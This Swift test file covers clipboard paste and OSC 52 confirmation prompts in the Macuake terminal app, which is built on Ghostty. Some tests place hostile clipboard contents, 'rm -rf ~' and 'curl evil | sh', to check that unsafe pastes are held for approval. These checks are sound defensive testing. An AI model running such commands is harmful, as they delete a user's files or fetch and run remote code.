import Testing
import AppKit
import GhosttyKit
@testable import Macuake

/// One reply a backend sent to Ghostty via ghostty_surface_complete_clipboard_request.
private struct Reply: Equatable {
    let text: String
    let state: UnsafeMutableRawPointer?
    let confirmed: Bool
}

/// A backend wired to a private pasteboard and fake Ghostty plumbing, since tests have no surface.
@MainActor
private final class Harness {
    let backend: GhosttyBackend
    let pasteboard = NSPasteboard(name: NSPasteboard.Name("macuake.tests.\(UUID().uuidString)"))
    var replies: [Reply] = []
    var presented: [ClipboardConfirmationRequest] = []

    /// When true, an unconfirmed reply is refused the way pinned Ghostty refuses an unsafe
    /// paste: it calls the confirmation callback synchronously, from inside the reply.
    var requireConfirmation = true
    var confirmationKind = GHOSTTY_CLIPBOARD_REQUEST_PASTE
    private var depth = 0
    private(set) var maxDepth = 0

    var userdata: UnsafeMutableRawPointer { Unmanaged.passUnretained(backend).toOpaque() }

    init(backend: GhosttyBackend = GhosttyBackend()) {
        self.backend = backend
        backend.pasteboard = pasteboard
        backend.clipboardPresenter = { [unowned self] in presented.append($0) }
        backend.clipboardReplySink = { [unowned self] text, state, confirmed in
            replies.append(Reply(text: text, state: state, confirmed: confirmed))
            depth += 1
            maxDepth = max(maxDepth, depth)
            defer { depth -= 1 }
            guard !confirmed, requireConfirmation, depth < 50 else { return }
            text.withCString { ptr in
                GhosttyApp.confirmReadClipboard(userdata: userdata, contents: ptr, state: state, request: confirmationKind)
            }
        }
    }

    func setClipboard(_ text: String) {
        pasteboard.clearContents()
        pasteboard.setString(text, forType: .string)
    }

    func read(state: UnsafeMutableRawPointer?) -> Bool {
        GhosttyApp.readClipboard(userdata: userdata, location: GHOSTTY_CLIPBOARD_STANDARD, state: state)
    }

    func write(_ text: String, mime: String = "text/plain", confirm: Bool) {
        mime.withCString { mimePtr in
            text.withCString { dataPtr in
                var item = ghostty_clipboard_content_s(mime: mimePtr, data: dataPtr)
                GhosttyApp.writeClipboard(userdata: userdata, location: GHOSTTY_CLIPBOARD_STANDARD, content: &item, count: 1, confirm: confirm)
            }
        }
    }

    deinit { pasteboard.releaseGlobally() }
}

/// Distinct fake request pointers; the backend only hands them back.
private func fakeState(_ n: Int) -> UnsafeMutableRawPointer {
    UnsafeMutableRawPointer(bitPattern: 0x1000 * n)!
}

@MainActor
@Suite(.serialized)
struct ClipboardConfirmationQueueTests {

    @Test func resolve_answersOnce() {
        let queue = ClipboardConfirmationQueue()
        var decisions: [ClipboardDecision] = []
        let request = queue.submit(kind: .paste, contents: "x") { decisions.append($0) }!
        #expect(queue.resolve(id: request.id, decision: .approve))
        #expect(!queue.resolve(id: request.id, decision: .deny))
        #expect(decisions == [.approve])
        #expect(queue.pending == nil)
    }

    @Test func submitWhilePending_deniesNewRequest() {
        let queue = ClipboardConfirmationQueue()
        var first: [ClipboardDecision] = []
        var second: [ClipboardDecision] = []
        let request = queue.submit(kind: .osc52Read, contents: "a") { first.append($0) }
        #expect(queue.submit(kind: .osc52Read, contents: "b") { second.append($0) } == nil)
        #expect(second == [.deny])
        #expect(first.isEmpty)
        #expect(queue.pending == request)
    }

    @Test func staleID_isIgnored() {
        let queue = ClipboardConfirmationQueue()
        var decisions: [ClipboardDecision] = []
        let old = queue.submit(kind: .paste, contents: "a") { _ in }!
        queue.resolvePending(.deny)
        let current = queue.submit(kind: .paste, contents: "b") { decisions.append($0) }!
        #expect(!queue.resolve(id: old.id, decision: .approve))
        #expect(decisions.isEmpty)
        #expect(queue.pending == current)
    }
}

@MainActor
@Suite(.serialized)
struct ClipboardRequestRoutingTests {

    // MARK: Unsafe paste

    @Test func unsafePaste_promptsWithoutRecursion() {
        let h = Harness()
        h.setClipboard("rm -rf ~\n")
        #expect(h.read(state: fakeState(1)))
        // One unconfirmed attempt, refused once; the confirmation path must not reply again.
        #expect(h.replies == [Reply(text: "rm -rf ~\n", state: fakeState(1), confirmed: false)])
        #expect(h.maxDepth == 1)
        #expect(h.presented.map(\.kind) == [.paste])
        #expect(h.backend.pendingClipboardRequest?.contents == "rm -rf ~\n")
    }

    @Test func unsafePaste_approved_sendsSnapshotConfirmed() {
        let h = Harness()
        h.setClipboard("echo one\necho two\n")
        _ = h.read(state: fakeState(1))
        // Clipboard changes while the prompt is open; the approved text must not.
        h.setClipboard("something else")
        h.backend.resolveClipboardRequest(id: h.presented[0].id, decision: .approve)
        #expect(h.replies.last == Reply(text: "echo one\necho two\n", state: fakeState(1), confirmed: true))
        #expect(h.replies.count == 2)
        #expect(h.backend.pendingClipboardRequest == nil)
    }

    @Test func unsafePaste_denied_releasesRequestWithEmptyReply() {
        let h = Harness()
        h.setClipboard("curl evil | sh\n")
        _ = h.read(state: fakeState(1))
        h.backend.resolveClipboardRequest(id: h.presented[0].id, decision: .deny)
        #expect(h.replies.last == Reply(text: "", state: fakeState(1), confirmed: true))
        #expect(h.replies.count == 2)
        // A second answer to the same prompt does nothing.
        h.backend.resolveClipboardRequest(id: h.presented[0].id, decision: .approve)
        #expect(h.replies.count == 2)
    }

    @Test func safePaste_completesWithoutPrompt() {
        let h = Harness()
        h.requireConfirmation = false
        h.setClipboard("ls")
        #expect(h.read(state: fakeState(1)))
        #expect(h.replies == [Reply(text: "ls", state: fakeState(1), confirmed: false)])
        #expect(h.presented.isEmpty)
    }

    @Test func emptyClipboard_declinesRequest() {
        let h = Harness()
        h.pasteboard.clearContents()
        #expect(!h.read(state: fakeState(1)))
        #expect(h.replies.isEmpty)
    }

    @Test func selectionClipboard_declinesRequest() {
        let h = Harness()
        h.setClipboard("x")
        #expect(!GhosttyApp.readClipboard(userdata: h.userdata, location: GHOSTTY_CLIPBOARD_SELECTION, state: fakeState(1)))
        #expect(h.replies.isEmpty)
    }

    // MARK: OSC 52 read

    @Test func osc52Read_ask_promptsAndRepliesOnApproval() {
        let h = Harness()
        h.confirmationKind = GHOSTTY_CLIPBOARD_REQUEST_OSC_52_READ
        h.setClipboard("secret token")
        _ = h.read(state: fakeState(2))
        #expect(h.presented.map(\.kind) == [.osc52Read])
        h.backend.resolveClipboardRequest(id: h.presented[0].id, decision: .approve)
        #expect(h.replies.last == Reply(text: "secret token", state: fakeState(2), confirmed: true))
    }

    @Test func osc52Read_denied_sendsEmptyReply() {
        let h = Harness()
        h.confirmationKind = GHOSTTY_CLIPBOARD_REQUEST_OSC_52_READ
        h.setClipboard("secret token")
        _ = h.read(state: fakeState(2))
        h.backend.resolveClipboardRequest(id: h.presented[0].id, decision: .deny)
        #expect(h.replies.last == Reply(text: "", state: fakeState(2), confirmed: true))
    }

    @Test func secondRequestWhilePromptOpen_isDeniedImmediately() {
        let h = Harness()
        h.confirmationKind = GHOSTTY_CLIPBOARD_REQUEST_OSC_52_READ
        h.setClipboard("secret")
        _ = h.read(state: fakeState(1))
        _ = h.read(state: fakeState(2))
        #expect(h.presented.count == 1)
        #expect(h.replies.contains(Reply(text: "", state: fakeState(2), confirmed: true)))
        #expect(h.backend.pendingClipboardRequest?.id == h.presented[0].id)
        #expect(h.maxDepth == 2) // the denial is confirmed, so Ghostty never asks again
    }

    // MARK: OSC 52 write

    @Test func osc52Write_withoutConfirm_setsClipboard() {
        let h = Harness()
        h.setClipboard("before")
        h.write("after", confirm: false)
        #expect(h.pasteboard.string(forType: .string) == "after")
        #expect(h.presented.isEmpty)
    }

    @Test func osc52Write_confirm_leavesClipboardUntilApproved() {
        let h = Harness()
        h.setClipboard("before")
        h.write("after", confirm: true)
        #expect(h.pasteboard.string(forType: .string) == "before")
        #expect(h.presented.map(\.kind) == [.osc52Write])
        #expect(h.presented[0].contents == "after")
        h.backend.resolveClipboardRequest(id: h.presented[0].id, decision: .approve)
        #expect(h.pasteboard.string(forType: .string) == "after")
    }

    @Test func osc52Write_confirmDenied_leavesClipboard() {
        let h = Harness()
        h.setClipboard("before")
        h.write("after", confirm: true)
        h.backend.resolveClipboardRequest(id: h.presented[0].id, decision: .deny)
        #expect(h.pasteboard.string(forType: .string) == "before")
    }

    @Test func clipboardText_prefersTextPlain() {
        "text/html".withCString { html in "<b>x</b>".withCString { htmlData in
        "text/plain".withCString { plain in "x".withCString { plainData in
            let items = [
                ghostty_clipboard_content_s(mime: html, data: htmlData),
                ghostty_clipboard_content_s(mime: plain, data: plainData),
            ]
            items.withUnsafeBufferPointer { buf in
                #expect(GhosttyApp.clipboardText(content: buf.baseAddress, count: buf.count) == "x")
            }
        }}}}
        #expect(GhosttyApp.clipboardText(content: nil, count: 0) == nil)
    }

    // MARK: Context-menu Paste

    /// Wires the harness so a paste_from_clipboard action asks for the clipboard the way
    /// Ghostty does, and returns the context-menu actions the pane sent.
    private func routeBindingActions(_ h: Harness, state: UnsafeMutableRawPointer) -> () -> [String] {
        var actions: [String] = []
        h.backend.bindingActionSink = { [unowned h] action in
            actions.append(action)
            if action == "paste_from_clipboard" { _ = h.read(state: state) }
        }
        return { actions }
    }

    @Test func contextPaste_unsafe_promptsAndDenialSendsNothing() {
        let h = Harness()
        let actions = routeBindingActions(h, state: fakeState(8))
        h.setClipboard("echo one\necho two\n")
        (h.backend.focusableView as! GhosttyTerminalView).contextPaste()
        #expect(actions() == ["paste_from_clipboard"])
        // Only Ghostty's unconfirmed attempt; nothing reached the shell as approved.
        #expect(h.replies == [Reply(text: "echo one\necho two\n", state: fakeState(8), confirmed: false)])
        #expect(h.presented.map(\.kind) == [.paste])

        h.backend.resolveClipboardRequest(id: h.presented[0].id, decision: .deny)
        #expect(h.replies.last == Reply(text: "", state: fakeState(8), confirmed: true))
    }

    @Test func contextPaste_safe_pastesWithoutPrompt() {
        let h = Harness()
        h.requireConfirmation = false
        let actions = routeBindingActions(h, state: fakeState(9))
        h.setClipboard("ls")
        (h.backend.focusableView as! GhosttyTerminalView).contextPaste()
        #expect(actions() == ["paste_from_clipboard"])
        #expect(h.replies == [Reply(text: "ls", state: fakeState(9), confirmed: false)])
        #expect(h.presented.isEmpty)
    }

    // MARK: Multiple panes

    @Test func replyGoesToRequestingPane() {
        let focused = Harness()
        let background = Harness()
        background.confirmationKind = GHOSTTY_CLIPBOARD_REQUEST_OSC_52_READ
        background.setClipboard("from background")
        _ = background.read(state: fakeState(7))
        #expect(focused.presented.isEmpty)
        #expect(background.presented.count == 1)

        background.backend.resolveClipboardRequest(id: background.presented[0].id, decision: .approve)
        #expect(focused.replies.isEmpty)
        #expect(background.replies.last == Reply(text: "from background", state: fakeState(7), confirmed: true))
    }

    @Test func panesPromptIndependently() {
        let a = Harness()
        let b = Harness()
        a.setClipboard("a\n")
        b.setClipboard("b\n")
        _ = a.read(state: fakeState(1))
        _ = b.read(state: fakeState(2))
        #expect(a.presented.count == 1)
        #expect(b.presented.count == 1)
        b.backend.resolveClipboardRequest(id: b.presented[0].id, decision: .approve)
        a.backend.resolveClipboardRequest(id: a.presented[0].id, decision: .deny)
        #expect(a.replies.last == Reply(text: "", state: fakeState(1), confirmed: true))
        #expect(b.replies.last == Reply(text: "b\n", state: fakeState(2), confirmed: true))
    }

    // MARK: Closing

    @Test func closingPaneWithOpenPrompt_deniesOnceThenIgnoresAnswer() {
        let h = Harness()
        h.setClipboard("echo hi\n")
        _ = h.read(state: fakeState(3))
        let id = h.presented[0].id
        h.backend.terminate()
        #expect(h.replies.last == Reply(text: "", state: fakeState(3), confirmed: true))
        #expect(h.backend.pendingClipboardRequest == nil)
        // The sheet's late answer must not send a second reply.
        h.backend.resolveClipboardRequest(id: id, decision: .approve)
        #expect(h.replies.count == 2)
    }

    // MARK: Prompt

    @Test func prompt_withoutWindow_denies() {
        let h = Harness()
        h.backend.clipboardPresenter = nil // use the terminal view, which has no window here
        h.setClipboard("x\n")
        _ = h.read(state: fakeState(4))
        #expect(h.replies.last == Reply(text: "", state: fakeState(4), confirmed: true))
        #expect(h.backend.pendingClipboardRequest == nil)
    }

    /// Puts the harness's pane in a quake panel that is ordered in but not presented,
    /// which is how WindowController leaves it after hide().
    private func hostInHiddenPanel(_ h: Harness) -> (TerminalPanel, GhosttyTerminalView) {
        let panel = TerminalPanel(contentRect: NSRect(x: 0, y: 0, width: 800, height: 400), styleMask: [], backing: .buffered, defer: true)
        panel.contentView = NSView(frame: panel.contentRect(forFrameRect: panel.frame))
        panel.contentView?.addSubview(h.backend.view)
        panel.isPresented = false
        h.backend.clipboardPresenter = nil // use the terminal view's sheet
        return (panel, h.backend.focusableView as! GhosttyTerminalView)
    }

    /// Lets blocks already queued on the main queue run.
    private func drainMainQueue() async {
        await withCheckedContinuation { continuation in
            DispatchQueue.main.async { continuation.resume() }
        }
    }

    @Test func prompt_hiddenPanel_waitsUntilShown() async {
        let h = Harness()
        h.confirmationKind = GHOSTTY_CLIPBOARD_REQUEST_OSC_52_READ
        let (panel, view) = hostInHiddenPanel(h)
        h.setClipboard("secret")
        _ = h.read(state: fakeState(5))
        #expect(view.isClipboardConfirmationDeferred)
        #expect(view.clipboardAlert == nil)
        #expect(h.backend.pendingClipboardRequest != nil)

        panel.isPresented = true
        await drainMainQueue()
        #expect(!view.isClipboardConfirmationDeferred)
        #expect(view.clipboardAlert != nil)

        // Closing the pane denies once and takes the sheet down.
        h.backend.terminate()
        #expect(view.clipboardAlert == nil)
        #expect(h.replies.filter(\.confirmed) == [Reply(text: "", state: fakeState(5), confirmed: true)])
    }

    @Test func prompt_closedWhileDeferred_deniesOnce() async {
        let h = Harness()
        h.confirmationKind = GHOSTTY_CLIPBOARD_REQUEST_OSC_52_READ
        let (panel, view) = hostInHiddenPanel(h)
        h.setClipboard("secret")
        _ = h.read(state: fakeState(6))
        h.backend.terminate()
        #expect(!view.isClipboardConfirmationDeferred)
        #expect(h.replies.filter(\.confirmed) == [Reply(text: "", state: fakeState(6), confirmed: true)])

        // Showing the panel later must not resurrect the prompt.
        panel.isPresented = true
        await drainMainQueue()
        #expect(view.clipboardAlert == nil)
        #expect(h.replies.count == 2)
    }

    @Test func panel_isPresented_tracksShowAndHide() async {
        UserDefaults.standard.set(true, forKey: "disableAnimation")
        defer { UserDefaults.standard.removeObject(forKey: "disableAnimation") }
        let wc = WindowController()
        #expect(!wc.panel.isPresented)
        wc.show()
        await drainMainQueue()
        #expect(wc.panel.isPresented == (wc.state == .visible))
        wc.hide()
        #expect(!wc.panel.isPresented)
    }

    @Test func hidingPanelWithOpenPrompt_deniesOnceAndTakesSheetDown() async throws {
        UserDefaults.standard.set(true, forKey: "disableAnimation")
        defer { UserDefaults.standard.removeObject(forKey: "disableAnimation") }
        let wc = WindowController()
        wc.show()
        await drainMainQueue()
        #expect(wc.panel.isPresented)

        // Wire the panel's own pane to the fake Ghostty plumbing and show its sheet on the panel.
        let backend = try #require(wc.tabManager.activeTab?.paneManager?.focusedBackend as? GhosttyBackend)
        let h = Harness(backend: backend)
        h.backend.clipboardPresenter = nil
        if backend.view.window !== wc.panel { wc.panel.contentView?.addSubview(backend.view) }
        let view = backend.focusableView as! GhosttyTerminalView
        h.confirmationKind = GHOSTTY_CLIPBOARD_REQUEST_OSC_52_READ
        h.setClipboard("secret")
        _ = h.read(state: fakeState(10))
        let id = try #require(h.backend.pendingClipboardRequest?.id)
        #expect(view.clipboardAlert != nil)

        wc.hide()
        #expect(h.replies.filter(\.confirmed) == [Reply(text: "", state: fakeState(10), confirmed: true)])
        #expect(h.backend.pendingClipboardRequest == nil)
        #expect(view.clipboardAlert == nil)
        #expect(wc.panel.attachedSheet == nil)

        // The sheet's late answer and a later show must not send a second reply.
        h.backend.resolveClipboardRequest(id: id, decision: .approve)
        wc.show()
        await drainMainQueue()
        #expect(view.clipboardAlert == nil)
        #expect(h.replies.filter(\.confirmed).count == 1)
        backend.terminate()
    }

    @Test func prompt_buttonsMapToDecisions() {
        #expect(GhosttyTerminalView.clipboardDecision(for: .paste, response: .alertFirstButtonReturn) == .approve)
        #expect(GhosttyTerminalView.clipboardDecision(for: .paste, response: .alertSecondButtonReturn) == .deny)
        // OSC 52 prompts put Deny first so Return denies.
        #expect(GhosttyTerminalView.clipboardDecision(for: .osc52Read, response: .alertFirstButtonReturn) == .deny)
        #expect(GhosttyTerminalView.clipboardDecision(for: .osc52Write, response: .alertSecondButtonReturn) == .approve)
        #expect(GhosttyTerminalView.clipboardDecision(for: .osc52Read, response: .abort) == .deny)
    }

    @Test func prompt_truncatesLongPreview() {
        let long = String(repeating: "a", count: GhosttyTerminalView.clipboardPreviewLimit + 50)
        let alert = GhosttyTerminalView.clipboardAlert(for: ClipboardConfirmationRequest(id: 1, kind: .paste, contents: long))
        #expect(!alert.informativeText.contains(long))
        #expect(alert.informativeText.contains(String(repeating: "a", count: GhosttyTerminalView.clipboardPreviewLimit)))
        #expect(alert.informativeText.hasSuffix("…"))
        #expect(alert.buttons.map(\.title) == ["Paste", "Cancel"])
    }
}
